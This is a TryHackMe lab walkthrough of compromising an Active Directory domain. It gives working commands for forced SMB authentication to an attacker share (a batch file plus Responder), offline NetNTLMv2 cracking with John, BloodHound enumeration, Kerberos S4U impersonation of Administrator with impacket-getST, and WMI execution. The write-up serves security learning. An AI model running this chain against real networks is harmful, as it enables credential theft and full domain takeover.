# TryHackMe — Active Directory: proxy Walkthrough

**Author:** ShadowR
**Target IP:** `10.49.150.4`
**Domain:** `ctf.local`
**Objective:** Obtain Administrator access and retrieve the flag.

## 1. Initial Enumeration — SMB

I started by examining the target's exposed SMB shares.

I discovered an accessible share that did not require a password. Inside it, I recovered three files:

- `IT-Portal.html`
- `IT-Onboarding-Checklist.txt`
- `IT-Credentials-Backup.txt`

The most interesting information was in the onboarding checklist.

### Important discovery

The checklist mentioned two automated services:

- `svc.scanner` — a file-scanning service that runs every two minutes.
- `svc.mssql` — a database backup service.

The credentials backup file also contained two old accounts:

| Username | Password | Status |
|---|---|---|
| `helpdesk.bob` | `[REDACTED]` | Disabled |
| `it.admin` | `[REDACTED]` | Disabled |

## 2. Testing Recovered Credentials

I attempted to authenticate using the archived credentials through Evil-WinRM.

```bash
evil-winrm -i 10.49.150.4 -u it.admin -p '[REDACTED]'
```

```bash
evil-winrm -i 10.49.150.4 -u helpdesk.bob -p '[REDACTED]'
```

Neither account provided access.

This suggested that the archived credentials were not useful for obtaining a remote session. I returned to the service-account information discovered during enumeration.

## 3. NTLM Authentication Capture

The onboarding checklist revealed that `svc.scanner` regularly accessed shared files.

I investigated whether accessing an attacker-controlled SMB share could trigger an authentication attempt.

I started Responder:

```bash
responder -I tun0
```

My initial attempt using a PowerShell reverse-shell command did not work.

I then tried a different approach using a batch file:

```bat
@echo off
dir \\192.168.169.15\shares > nul 2>&1
```

**Important:** This is not a reverse shell. It attempts to access an SMB share, which can trigger Windows authentication to that server.

After the authentication attempt, Responder captured a NetNTLMv2 challenge-response for:

```text
svc.scanner
```

I saved the captured response into `hash.txt`.

*For a publicly shared write-up, the complete captured response should be redacted.*

## 4. Cracking the NetNTLMv2 Response

I used John the Ripper with the RockYou wordlist.

```bash
john --format=netntlmv2 --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

John successfully recovered the service account's password.

**Recovered account:** `svc.scanner`
**Password:** `[REDACTED]`

This gave me valid credentials for further Active Directory enumeration.

## 5. Active Directory Enumeration — BloodHound

At this stage, I had valid credentials but did not yet know what privileges the account possessed.

I used BloodHound Python to collect Active Directory information.

```bash
bloodhound-python -u svc.scanner \
-p '[REDACTED]' \
-d ctf.local \
-ns 10.49.150.4 \
-c all \
--zip
```

The command collected domain information and packaged the results into a ZIP file for BloodHound.

After importing the data, I examined the relationships and permissions associated with `svc.scanner`.

### Important discovery: Constrained Delegation

BloodHound revealed that `svc.scanner` had constrained delegation configured for:

```text
cifs/DC01.ctf.local
```

This was the key discovery.

Constrained delegation allows a service account to request Kerberos service tickets on behalf of another user, but only for specified services.

The CIFS service is associated with file-sharing access, making this delegation relationship particularly interesting.

## 6. Kerberos Exploitation — S4U

I investigated the delegation relationship and used Impacket's `getST` to request a service ticket while impersonating Administrator.

```bash
impacket-getST \
-spn cifs/DC01.ctf.local \
-dc-ip [VERIFY_DC_IP] \
-impersonate Administrator \
ctf.local/svc.scanner:'[REDACTED]'
```

The command uses the service account's delegation privileges to obtain a Kerberos service ticket for the specified CIFS service while impersonating Administrator.

The process involves the Kerberos S4U extensions:

- **S4U2Self:** Allows a service to obtain a ticket on behalf of a user.
- **S4U2Proxy:** Allows a service to obtain a ticket to an allowed downstream service on behalf of that user.

The resulting ticket was saved as a credential cache file.

## 7. Using the Kerberos Ticket

I exported the ticket using the `KRB5CCNAME` environment variable:

```bash
export KRB5CCNAME=Administrator@cifs_DC01.ctf.local@CTF.LOCAL.ccache
```

I then used Impacket's WMI execution tool with Kerberos authentication:

```bash
impacket-wmiexec -k -no-pass \
ctf.local/Administrator@DC01.ctf.local
```

The `-k` option enables Kerberos authentication, while `-no-pass` prevents password authentication.

The cached Kerberos ticket was used for authentication.

I successfully obtained an Administrator-level session.

## 8. Retrieving the Flag

Finally, I read the flag from Administrator's desktop:

```cmd
type Users\Administrator\Desktop\flag.txt
```

**Flag:**

```text
THM{S4U2S3lf_C0nstr41ned_D3l3g4t10n_2_DA}
```

## 9. What I Learned

This room helped me understand several important Active Directory concepts:

1. **SMB Enumeration:** Accessible shares can expose useful organizational information.
2. **Service Accounts:** Automated services can have credentials and permissions worth investigating.
3. **NTLM Authentication:** SMB access can trigger authentication attempts that expose challenge-response material.
4. **NetNTLMv2 Cracking:** Captured challenge-response material can sometimes be cracked offline.
5. **BloodHound:** Helps identify relationships and privilege paths in Active Directory.
6. **Constrained Delegation:** Allows a service account to request tickets for specific services on behalf of other users.
7. **Kerberos S4U:** S4U2Self and S4U2Proxy are important mechanisms in delegation-based attacks.
8. **Impacket:** Provides tools for interacting with Kerberos and Windows services.

## Conclusion

The attack path began with anonymous SMB access and information gathering. The discovered service account eventually provided an entry point for Active Directory enumeration.

BloodHound revealed a constrained delegation relationship, which made it possible to use Kerberos S4U to impersonate Administrator for the permitted CIFS service.

This ultimately allowed me to authenticate through WMI and retrieve the flag.

**Room completed.**
